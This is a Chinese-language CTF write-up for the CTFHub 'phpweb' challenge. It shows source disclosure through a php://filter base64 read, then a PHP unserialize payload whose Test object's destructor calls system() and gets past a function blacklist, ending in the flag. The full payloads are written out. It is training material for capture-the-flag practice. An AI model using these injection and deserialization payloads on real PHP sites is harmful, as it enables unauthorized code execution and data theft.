---
layout: null
---

### 题目名称：phpweb

题目来源：CTFHub（原题：2020-网鼎杯-朱雀组-Web-phpweb）

题目类别：Web

题目描述：

![phpweb 首页](Ch-ph-wp31-1.jpg)

打开是一张黑板的时钟图片，页面每 5 秒自动刷新一次，时间一直在走。

源码里有一个隐藏表单，会自动提交：

```html
<script language=javascript>
  setTimeout("document.form1.submit()",5000)
</script>
<form id=form1 name=form1 action="index.php" method="post">
  <input type="hidden" id="func" name="func" value='date'>
  <input type="hidden" id="p" name="p" value='Y-m-d h:i:s a'>
</form>
```

### 解题思路

时钟上的时间来自 date('Y-m-d h:i:s a')，参数名叫 func 和 p，一看就知道后端在拿这两个参数做动态函数调用，等价于 $func($p)。

先试 func=system 和 func=phpinfo，页面都回 Hacker...，说明有函数黑名单。但 func=file_get_contents 能用，而且返回值会打印到页面上，于是用它读源码：p 传 php://filter 的 base64 过滤器，把 index.php 的源码读出来。

源码里有个 Test 类，它的 __destruct 里直接调用了 gettime($this->func, $this->p)，而 gettime 内部就是 call_user_func——这条路径完全绕过了 in_array 黑名单检查。而 unserialize 本身不在黑名单里，所以只要反序列化出一个 Test 对象，把 func 设成 system、p 设成要执行的命令，脚本结束销毁对象时就会执行命令。

拿到命令执行之后先 ls /，发现 flag 并不叫 flag，而是带随机后缀的 flag_1282311089，cat 它就得到 flag。

### 详细步骤

1. 打开页面，是一个会走的时钟，源码里每 5 秒自动 POST 一次 func=date&p=Y-m-d h:i:s a

2. 试几个函数，确认黑名单

    ```
    func=system&p=ls       →  Hacker...
    func=phpinfo&p=        →  Hacker...
    func=file_get_contents →  正常返回
    ```

3. 用 file_get_contents 读源码，p 传 php://filter

    ```
    ?func=file_get_contents&p=php://filter/convert.base64-encode/resource=index.php
    ```

    页面返回一大段 base64，解码后就是 index.php 的源码

4. 源码里的关键部分

    ```php
    function gettime($func, $p) {
      $result = call_user_func($func, $p);
      if (gettype($result) == "string") return $result;
      else return "";
    }

    class Test {
      var $p = "Y-m-d h:i:s a";
      var $func = "date";
      function __destruct() {
        if ($this->func != "") {
          echo gettime($this->func, $this->p);
        }
      }
    }

    $func = strtolower($_REQUEST["func"]);
    if (!in_array($func, $disable_fun)) {
      echo gettime($func, $p);
    } else {
      die("Hacker...");
    }
    ```

    Test::__destruct 里的 gettime 不经过 in_array，这就是绕过点

5. 构造反序列化 payload，func 设成 unserialize，p 是一个 Test 对象

    ```
    func=unserialize&p=O:4:"Test":2:{s:4:"func";s:6:"system";s:1:"p";s:2:"ls";}
    ```

    对象销毁时执行 system('ls')

6. 先看根目录

    ```
    func=unserialize&p=O:4:"Test":2:{s:4:"func";s:6:"system";s:1:"p";s:2:"ls";}
    ```

    发现根目录下是 flag_1282311089，不是普通的 flag

7. 读这个文件

    ```
    func=unserialize&p=O:4:"Test":2:{s:4:"func";s:6:"system";s:1:"p";s:20:"cat /flag_1282311089";}
    ```

    页面返回 ctfhub{9983d65fae6ac68abf76d70e}，获得flag

### Payload

```
func=unserialize&p=O:4:"Test":2:{s:4:"func";s:6:"system";s:1:"p";s:20:"cat /flag_1282311089";}
```

### flag

ctfhub{9983d65fae6ac68abf76d70e}

### 总结&反思
